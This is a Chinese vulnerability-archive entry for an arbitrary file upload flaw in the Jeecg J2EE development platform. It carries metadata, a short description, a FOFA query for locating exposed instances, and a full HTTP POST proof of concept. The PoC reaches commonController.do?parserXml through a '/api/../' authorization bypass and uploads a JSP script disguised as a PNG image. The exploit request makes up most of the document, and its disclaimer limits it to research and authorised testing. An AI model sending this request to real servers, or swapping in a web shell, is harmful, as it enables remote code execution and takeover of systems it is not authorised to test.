---
title: Jeecg任意文件上传漏洞
cve: ''
severity: 高危
type: 任意文件上传
vendor: jeecg
product: Jeecg
published: '2024-07-25'
poc: Public
language: http
source: https://github.com/wy876/POC/assets/139549762/2478f8a3-cabf-46a8-abed-721fd81d9d81)
biupoc_url: https://poc.biu.life/ti/a2VspYqpxAhcSScWGYeVNfHrJ8HWizpEHlKQY28Lx3bw4VJWRG3ZbDb4PAb7g4RsYM56VmUtK5c
references:
- https://www.ddpoc.com/DVB-2024-7630.html
---

# Jeecg任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a2VspYqpxAhcSScWGYeVNfHrJ8HWizpEHlKQY28Lx3bw4VJWRG3ZbDb4PAb7g4RsYM56VmUtK5c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件上传
- **影响产品**：Jeecg
- **收录日期**：2024-07-25
- **PoC 状态**：Public

## 描述

JEECG是一款基于代码生成器的J2EE快速开发平台,系统存在授权绕过上传.zip文件解压生成恶意jsp脚本文件

## PoC

```http
## Jeecg任意文件上传漏洞



Jeecg  快速开发平台，可以应用在任何J2EE项目的开发中，尤其适合企业信息管理系统（MIS）、内部办公系统（OA）、企业资源计划系统（ERP）、客户关系管理系统（CRM）等，其半智能手工Merge的开发方式，可以显著提高开发效率70%以上，极大降低开发成本。其commonController.do接口存在任意文件上传漏洞，可悲攻击者上传恶意脚本，导致服务器被控。



## fofa

```

app="JEECG"

```



## poc

```

POST /api/../commonController.do?parserXml HTTP/1.1

Host: x.x.x.x

Accept-Encoding: gzip, deflate

Content-Length: 463

User-Agent: Mozilla/2.0 (compatible; MSIE 3.01; Windows 95

Content-Type: multipart/form-data; boundary=----WebKitFormBoundarygcflwtei

Connection: close



------WebKitFormBoundarygcflwtei

Content-Disposition: form-data; "name="name"



zW9YCa.png

------WebKitFormBoundarygcflwtei

ontent-Disposition: form-data; name="documentTitle"



blank

------WebKitFormBoundarygcflwtei

Content-Disposition: form-data; name="file"; filename="zW9YCa.jsp"

Content-Type: image/png



<% out.println("HelloWorld");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>

------WebKitFormBoundarygcflwtei--

```

![a10d70f9a0848a20dd6ebc0f5f6990de](https://github.com/wy876/POC/assets/139549762/2478f8a3-cabf-46a8-abed-721fd81d9d81)



![4d05607351d88cb56932ae7a9c7bf399](https://github.com/wy876/POC/assets/139549762/de06459c-ad80-4711-8242-eaab2c6b2881)
```

独立文件：[`pocs/2024/2024_jeecg任意文件上传漏洞.http`](../../pocs/2024/2024_jeecg任意文件上传漏洞.http)


## 参考链接

- 来源：https://github.com/wy876/POC/assets/139549762/2478f8a3-cabf-46a8-abed-721fd81d9d81)
- https://www.ddpoc.com/DVB-2024-7630.html
